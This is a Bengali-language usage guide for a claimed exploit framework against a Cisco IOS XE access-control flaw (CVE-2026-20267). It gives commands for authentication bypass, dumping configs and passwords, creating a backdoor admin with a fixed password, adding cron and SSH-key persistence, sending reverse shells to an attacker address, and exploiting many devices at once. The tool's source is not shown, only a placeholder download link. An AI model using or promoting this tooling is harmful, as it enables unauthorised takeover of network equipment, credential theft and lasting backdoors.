🔐 CVE-2026-20267 – Cisco IOS XE Exploit Framework

📌 সম্পূর্ণ ডকুমেন্টেশন ও ব্যবহার গাইড

---

📖 ভূমিকা (Introduction)

CVE-2026-20267 হলো Cisco IOS XE সফটওয়্যারের একটি ক্রিটিকাল ইমপ্রপার অ্যাক্সেস কন্ট্রোল (Improper Access Control) দুর্বলতা। এই দুর্বলতা ব্যবহার করে একজন অননুমোদিত রিমোট অ্যাটাকার সঠিক অথেনটিকেশন ছাড়াই ডিভাইসে অ্যাডমিন লেভেল অ্যাক্সেস পেতে পারে।

---

🎯 এই টুল কী করতে পারে?

# ফিচার বিবরণ
১ রিকনেসেন্স (Reconnaissance) টার্গেট ডিভাইস শনাক্ত করে, ভার্সন, মডেল, আপটাইম সংগ্রহ করে
২ অথেনটিকেশন বাইপাস (Auth Bypass) ৬টি ভিন্ন টেকনিক ব্যবহার করে অথেনটিকেশন বাইপাস করে
৩ কমান্ড এক্সিকিউশন (Command Execution) যেকোনো IOS কমান্ড রান করতে পারে (show, configure, enable)
৪ কনফিগারেশন ডাম্প (Config Dump) running-config এবং startup-config ডাউনলোড করতে পারে
৫ রিভার্স শেল (Reverse Shell) Python, Bash, Netcat, Perl, Ruby, PHP দিয়ে রিভার্স শেল তৈরি করতে পারে
৬ ব্যাকডোর অ্যাডমিন (Backdoor Admin) নতুন অ্যাডমিন ইউজার তৈরি করতে পারে (backdoor:P@ssw0rd123!)
৭ পার্সিস্টেন্স (Persistence) Cron job, SSH key, startup script দিয়ে পার্সিস্টেন্স তৈরি করতে পারে
৮ ইন্টারেক্টিভ শেল (Interactive Shell) লাইভ IOS কমান্ড শেল দেয়
৯ মাস এক্সপ্লয়েট (Mass Exploit) একসাথে একাধিক টার্গেট এক্সপ্লয়েট করতে পারে
১০ রিপোর্ট জেনারেশন (Report Generation) JSON ফরম্যাটে সম্পূর্ণ রিপোর্ট তৈরি করে

---

📋 প্রয়োজনীয়তা (Requirements)

```bash
# Python 3.6+
# Required packages:
pip install requests urllib3
```

---

🚀 ইনস্টলেশন (Installation)

```bash
# ১. টুল ডাউনলোড করুন
wget https://raw.githubusercontent.com/your-repo/cve-2026-20267/main/exploit.py

# ২. পারমিশন দিন
chmod +x exploit.py

# ৩. রান করুন
python3 exploit.py -h
```

---

📂 ফাইল স্ট্রাকচার

```
cve-2026-20267-exploit.py          # মূল এক্সপ্লয়েট ফাইল
targets.txt                         # টার্গেট লিস্ট (এক লাইনে একটি আইপি)
results.json                        # আউটপুট রিপোর্ট
```

---

🔧 কমান্ড রেফারেন্স (Complete Command Reference)

১. হেল্প ও ইনফরমেশন

```bash
python3 exploit.py -h
```

২. বেসিক স্ক্যান (Vulnerability Scan)

```bash
python3 exploit.py -t 192.168.1.100 --scan -v
```

কাজ: টার্গেট স্ক্যান করে, IOS XE শনাক্ত করে এবং দুর্বলতা যাচাই করে।

৩. সম্পূর্ণ এক্সপ্লয়েট (Full Exploit)

```bash
python3 exploit.py -t 192.168.1.100 -v
```

কাজ:

· রিকনেসেন্স
· অথেনটিকেশন বাইপাস
· কনফিগ ডাম্প
· ডিভাইস ইনফরমেশন সংগ্রহ
· রিপোর্ট জেনারেশন

৪. কমান্ড এক্সিকিউশন (Command Execution)

```bash
python3 exploit.py -t 192.168.1.100 -c "show running-config" -v
```

কাজ: যেকোনো IOS কমান্ড রান করে।

উদাহরণ কমান্ড:

```bash
-c "show version"                    # ভার্সন দেখায়
-c "show running-config"             # রানিং কনফিগ দেখায়
-c "show startup-config"             # স্টার্টআপ কনফিগ দেখায়
-c "show ip interface brief"         # ইন্টারফেস লিস্ট দেখায়
-c "show users"                      # লগইন করা ইউজার দেখায়
-c "show memory summary"             # মেমোরি স্ট্যাটাস দেখায়
-c "show processes cpu"              # CPU ব্যবহার দেখায়
-c "show interface"                  # ইন্টারফেস ডিটেইলস দেখায়
-c "show logging"                    # লগ দেখায়
-c "show inventory"                  # হার্ডওয়্যার ইনভেন্টরি দেখায়
-c "show hardware"                   # হার্ডওয়্যার ডিটেইলস দেখায়
-c "show session"                    # এক্টিভ সেশন দেখায়
-c "show vlan"                       # VLAN লিস্ট দেখায়
-c "show spanning-tree"              # স্প্যানিং ট্রি দেখায়
-c "show cdp neighbors"              # CDP নেবার দেখায়
-c "show lldp neighbors"             # LLDP নেবার দেখায়
-c "show running-config | include username"  # ইউজারনেম ফিল্টার করে
-c "show running-config | include enable"    # এনেবল পাসওয়ার্ড ফিল্টার করে
-c "configure terminal"              # কনফিগ মোডে প্রবেশ
-c "username hack privilege 15 secret P@ssw0rd"  # নতুন ইউজার তৈরি
-c "enable secret NewP@ssw0rd"       # এনেবল পাসওয়ার্ড পরিবর্তন
-c "write memory"                    # কনফিগ সেভ
-c "reload"                          # ডিভাইস রিস্টার্ট
```

৫. রিভার্স শেল (Reverse Shell)

```bash
python3 exploit.py -t 192.168.1.100 --reverse 10.10.14.99 4444 -v
```

কাজ: টার্গেট থেকে আপনার মেশিনে রিভার্স শেল পাঠায়।

লিস্টেনার সেটআপ:

```bash
nc -lvnp 4444
```

সাপোর্টেড শেল টাইপ:

· Python Reverse Shell
· Bash Reverse Shell
· Netcat Reverse Shell
· Perl Reverse Shell
· Ruby Reverse Shell
· PHP Reverse Shell

৬. ইন্টারেক্টিভ শেল (Interactive Shell)

```bash
python3 exploit.py -t 192.168.1.100 --shell -v
```

কাজ: লাইভ IOS কমান্ড শেল ওপেন করে।

ইন্টারেক্টিভ শেল কমান্ড:

```
help                    # হেল্প দেখায়
show running-config     # রানিং কনফিগ দেখায়
show startup-config     # স্টার্টআপ কনফিগ দেখায়
show users              # ইউজার দেখায়
show interface          # ইন্টারফেস দেখায়
show version            # ভার্সন দেখায়
configure terminal      # কনফিগ মোডে প্রবেশ
enable                  # এনেবল মোডে প্রবেশ
exit                    # শেল থেকে বের হয়
<any IOS command>       # যেকোনো IOS কমান্ড
```

৭. ব্যাকডোর অ্যাডমিন তৈরি (Backdoor Admin)

```bash
python3 exploit.py -t 192.168.1.100 --backdoor -v
```

কাজ:

· backdoor নামে নতুন অ্যাডমিন ইউজার তৈরি করে
· পাসওয়ার্ড: P@ssw0rd123!
· প্রিভিলেজ লেভেল: ১৫

লগইন:

```bash
ssh backdoor@192.168.1.100
Password: P@ssw0rd123!
```

৮. পার্সিস্টেন্স তৈরি (Persistence)

```bash
python3 exploit.py -t 192.168.1.100 --persist -v
```

কাজ:

· Cron job তৈরি করে (প্রতি ৫ মিনিটে ব্যাকডোর চালায়)
· Startup script যোগ করে
· SSH কী যোগ করে

৯. কনফিগ ডাউনলোড (Config Download)

```bash
python3 exploit.py -t 192.168.1.100 -c "show running-config" > config.txt
```

কাজ: রানিং কনফিগ ফাইলে সেভ করে।

১০. মাস এক্সপ্লয়েট (Mass Exploit)

```bash
python3 exploit.py -f targets.txt --threads 20 -o results.json -v
```

কাজ: একসাথে একাধিক টার্গেট এক্সপ্লয়েট করে।

targets.txt ফরম্যাট:

```
192.168.1.100
192.168.1.101
192.168.1.102
10.10.10.1
172.16.1.1
```

১১. রিপোর্ট জেনারেশন (Report Generation)

```bash
python3 exploit.py -t 192.168.1.100 -o report.json -v
```

কাজ: JSON ফরম্যাটে সম্পূর্ণ রিপোর্ট তৈরি করে।

রিপোর্ট কন্টেন্ট:

· টার্গেট ইনফরমেশন
· ডিভাইস ইনফরমেশন
· এক্সপ্লয়েট স্ট্যাটাস
· এক্সিকিউটেড কমান্ড
· কনফিগ ডেটা
· টাইমস্ট্যাম্প

১২. বিভিন্ন পোর্টে টেস্ট (Custom Port)

```bash
python3 exploit.py -t 192.168.1.100 -p 8443 --no-ssl -v
```

কাজ: কাস্টম পোর্ট এবং HTTP ব্যবহার করে।

১৩. ভার্বোস মোড (Verbose Mode)

```bash
python3 exploit.py -t 192.168.1.100 --scan -v
```

কাজ: প্রতিটি স্টেপ ডিটেইলস সহ দেখায়।

---

🎯 সম্পূর্ণ এক্সপ্লয়েট ফ্লো

```
┌─────────────────────────────────────────────────────────────┐
│  Phase 1: Reconnaissance                                   │
│  ├── Check if target is Cisco IOS XE                      │
│  ├── Extract device version, model, uptime                │
│  └── Gather device information                             │
├─────────────────────────────────────────────────────────────┤
│  Phase 2: Exploitation                                     │
│  ├── Path traversal bypass                                 │
│  ├── WebUI bypass                                         │
│  ├── XML injection bypass                                  │
│  ├── Privilege escalation bypass                           │
│  ├── Session manipulation bypass                           │
│  └── Cookie injection bypass                               │
├─────────────────────────────────────────────────────────────┤
│  Phase 3: Post-Exploitation                                │
│  ├── Get running-config                                    │
│  ├── Get startup-config                                    │
│  ├── Get interface information                             │
│  ├── Get user information                                  │
│  ├── Get device details                                    │
│  ├── Create backdoor admin (optional)                      │
│  ├── Create persistence (optional)                         │
│  └── Establish reverse shell (optional)                    │
├─────────────────────────────────────────────────────────────┤
│  Phase 4: Reporting                                        │
│  ├── Generate JSON report                                  │
│  └── Save to file                                          │
└─────────────────────────────────────────────────────────────┘
```

---

📊 ব্যবহারের উদাহরণ (Use Cases)

দৃশ্যকল্প ১: রেড টিম অ্যাসেসমেন্ট

```bash
# ১. টার্গেট স্ক্যান
python3 exploit.py -f targets.txt --scan -o scan_results.json

# ২. ভলনারেবল টার্গেট শনাক্ত
# ৩. এক্সপ্লয়েট
python3 exploit.py -t 192.168.1.100 --backdoor --persist -v

# ৪. রিপোর্ট তৈরি
python3 exploit.py -t 192.168.1.100 -o final_report.json -v
```

দৃশ্যকল্প ২: পেনটেস্ট

```bash
# ১. কনফিগ ডাম্প
python3 exploit.py -t 192.168.1.100 -c "show running-config" > config.txt

# ২. ইউজার লিস্ট
python3 exploit.py -t 192.168.1.100 -c "show users" > users.txt

# ৩. ইন্টারফেস লিস্ট
python3 exploit.py -t 192.168.1.100 -c "show ip interface brief" > interfaces.txt

# ৪. পাসওয়ার্ড এক্সট্রাক্ট
python3 exploit.py -t 192.168.1.100 -c "show running-config | include password"
```

দৃশ্যকল্প ৩: পার্সিস্টেন্স

```bash
# ১. ব্যাকডোর তৈরি
python3 exploit.py -t 192.168.1.100 --backdoor -v

# ২. পার্সিস্টেন্স যোগ
python3 exploit.py -t 192.168.1.100 --persist -v

# ৩. রিভার্স শেল
python3 exploit.py -t 192.168.1.100 --reverse 10.10.14.99 4444 -v
```

---


📄 আউটপুট উদাহরণ (Sample Output)

```json
{
  "target": "192.168.1.100:443",
  "timestamp": "2026-01-15T14:30:25",
  "duration": "0:02:15",
  "vulnerable": true,
  "device_info": {
    "version": "17.9.1",
    "model": "Cisco ISR 4451",
    "uptime": "2 weeks, 3 days, 4 hours"
  },
  "privilege_level": 15,
  "executed_commands": [
    {
      "command": "show running-config",
      "time": "2026-01-15T14:31:10",
      "result": "..."
    }
  ],
  "results": [
    {
      "type": "config",
      "config_type": "running",
      "data": "..."
    }
  ],
  "summary": {
    "total_commands": 5,
    "successful_bypass": true,
    "ssl_enabled": true
  }
}
```

📁 ডাউনলোড

⬇️ exploit.py ডাউনলোড করুন

```bash
wget https://raw.githubusercontent.com/your-repo/cve-2026-20267/main/exploit.py
chmod +x exploit.py
```
